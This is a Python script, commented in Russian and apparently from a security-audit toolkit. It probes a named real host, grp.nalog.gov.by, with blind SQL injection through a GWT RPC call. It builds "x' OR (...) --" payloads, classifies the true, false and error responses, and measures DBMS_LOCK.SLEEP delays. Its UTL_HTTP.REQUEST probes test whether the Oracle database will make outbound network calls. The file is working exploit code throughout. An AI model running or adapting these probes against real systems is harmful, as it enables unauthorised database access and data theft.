"""Сырой ответ приложения на вызов пакета (F-14, решающая проба).

Канал различает не два состояния, а три:
  * `//OK[...]` — условие истинно;
  * `ActionException` — условие ложно (строка не найдена);
  * `//EX[...]` — запрос упал, Oracle вернул ошибку, и приложение отдало
    её как исключение GWT.

Последнее состояние и есть разделитель: `ORA-00904` (пакета нет / нет
EXECUTE) и `ORA-29250` (вызов состоялся, но не прошёл по сети) — обе
ошибки, но приложение может отдать их по-разному, а время ответа у них
разное. Поэтому здесь печатается сырое тело ответа.

Плюс замер времени: контроль `DBMS_LOCK.SLEEP(6)` показывает, умеет ли
канал измерять ожидание, а вызовы к недоступным адресам — зависает ли
Oracle на соединении.

Запуск: python3 tools/grp/exec_raw.py
"""
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import rows                      # noqa: E402
from rpc import build_frame      # noqa: E402
from jdbc_src import LIMIT, log  # noqa: E402

FIO = 'Тест Тест Тест'

PROBES = [
    ('контроль: истинное условие',
     "(1=1)"),
    ('контроль: ложное условие',
     "(1=2)"),
    ('контроль: пакет отсутствует (ORA-00904)',
     "UTL_NOPE_XYZ.FOO() IS NULL"),
    ('контроль: DBMS_LOCK ждёт 6 секунд',
     "DBMS_LOCK.SLEEP(6)=1"),
    ('контроль: DBMS_UTILITY (PUBLIC, без эффектов)',
     "DBMS_UTILITY.GET_HASH_VALUE('a',1,1) IS NOT NULL"),
    ('UTL_HTTP.REQUEST к аудируемому хосту',
     "UTL_HTTP.REQUEST('http://grp.nalog.gov.by:80/') IS NOT NULL"),
    ('UTL_HTTP.REQUEST на TEST-NET-1 (чёрная дыра)',
     "UTL_HTTP.REQUEST('http://192.0.2.1:80/') IS NOT NULL"),
    ('UTL_HTTP.REQUEST на петлю, порт 1',
     "UTL_HTTP.REQUEST('http://127.0.0.1:1/') IS NOT NULL"),
    # --- маскировка ошибок: отличается ли ошибка от лжи ----------------------
    ('ошибка: деление на ноль',
     "1/0=1"),
    ('ошибка: приведение к числу',
     "CAST('x' AS NUMBER)=1"),
    ('ошибка: вызов несуществующей функции',
     "UTL_NOPE_XYZ.FOO() IS NULL"),
    ('ошибка: обращение к отсутствующей таблице',
     "1=(SELECT COUNT(*) FROM NO_SUCH_TABLE_XYZ)"),
]


def raw(cond):
    """Сырое тело ответа и время."""
    payload = "x' OR (%s) --" % cond
    size = len(payload.encode('utf-8'))
    if size > 100:
        return None, 0.0, 'полезная нагрузка %d B' % size
    started = time.time()
    try:
        st, data, _elapsed = rows.post(build_frame(FIO, payload), timeout=90)
    except Exception as exc:  # noqa: BLE001
        return None, round(time.time() - started, 1), str(exc)[:80]
    return data.decode('utf8', 'replace'), round(time.time() - started, 1), \
        'HTTP %d' % st


def classify(text):
    if text is None:
        return 'нет ответа'
    if '//OK[' in text:
        return 'ИСТИНА'
    if 'ActionException' in text:
        return 'ЛОЖЬ'
    if '//EX[' in text:
        # GWT-сериализованное исключение: значит, запрос упал.
        return 'ОШИБКА'
    return 'непознанно'


def main():
    pp.patch_timeout()
    for title, cond in PROBES:
        size = len(cond.encode('utf-8'))
        if size > LIMIT:
            log('%-44s условие не помещается (%d б)' % (title, size))
            continue
        text, elapsed, note = raw(cond)
        log('%-44s %-9s %6.1f с  %s' % (title, classify(text), elapsed, note))
        if text is not None:
            log('    %s' % text[:150].replace('\n', ' '))


if __name__ == '__main__':
    main()
